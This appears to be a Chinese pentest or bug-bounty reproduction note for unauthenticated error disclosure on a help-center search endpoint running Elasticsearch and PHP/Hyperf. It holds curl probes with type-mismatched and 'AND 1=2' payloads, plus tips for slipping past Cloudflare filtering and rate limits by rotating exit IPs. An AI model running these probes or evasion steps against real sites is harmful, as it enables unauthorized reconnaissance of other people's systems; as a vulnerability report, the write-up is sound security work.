# 帮助中心检索接口 /hc/click-search 未认证异常回显（ES + PHP 栈）

## 前置
- 接口形如 `POST /hc/click-search`，`Content-Type: application/json`，无需 Cookie/账号。
- 目标前置 Cloudflare：**必须走 JSON 请求体**；urlencoded 里带单引号 / `AND` 会被 CF 403。
- 串行发送、间隔 ≥4s 并轮换出口，否则 CF 回 `error code: 1005` 或 TLS unexpected eof。

## 步骤
```bash
H='https://<host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
J='Content-Type: application/json'

# 1) 正常基线
curl -sS -k --noproxy '*' -A "$UA" -H "$J" "$H/hc/click-search" \
  --data '{"article_id":1,"locale":"en","project":1,"query":"steam"}'

# 2) 类型错配 → 触发 Elasticsearch 原始异常（索引名/UUID/节点/完整 query DSL）
curl -sS -k --noproxy '*' -A "$UA" -H "$J" "$H/hc/click-search" \
  --data '{"article_id":"1 AND 1=2","locale":"en","project":"1","query":"steam"}'

# 3) 整型参数传字符串 → PHP TypeError 回显绝对路径 + 文件 + 行号
curl -sS -k --noproxy '*' -A "$UA" -H "$J" "$H/hc/click-search" \
  --data '{"article_id":"abc","locale":"en","project":"abc","query":"steam"}'

# 4) 字符串参数传对象 → 另一个 DAO 方法/行号
curl -sS -k --noproxy '*' -A "$UA" -H "$J" "$H/hc/click-search" \
  --data '{"article_id":1,"locale":"en","project":1,"query":{"match_all":{}}}'
```

## 判据
- 响应 HTTP 200 但 `errcode:-1`，`msg` 里是原始异常：
  - ES：`query_shard_exception` / `search_phase_execution_exception`，含 `index`（形如 `<product>-prod-articles`）、`node`、`failed_shards`，以及完整 DSL（`match_phrase` 的字段与取值）。
  - PHP：`Hyperf` 代理路径 `/var/www/<svc>/runtime/container/proxy/<Ctl>.proxy.php on line N` + `App\Service\Db\XxxDao::method(): Argument #n`。
- 后端把异常原文透传给客户端 ⇒ 未认证信息泄露成立。

## 常见失败原因 / 注意
- 403（CF）→ 改用 JSON body，不要用 x-www-form-urlencoded 拼 `'` / `AND`。
- `error code: 1005` 或 TLS eof → 出口被限速，降频/换 IP。
- 参数是强类型（`must be of type int/string`）⇒ 这里**不是 SQL 注入**，不要外推为注入。

## 影响
拿到内部架构坐标：ES 索引名/UUID/节点名、查询构造方式、服务名、框架（Hyperf/PHP）、类方法名与源码行号。为后续针对该内部服务的定向测试提供精确定位；本身不产出业务数据，定 low。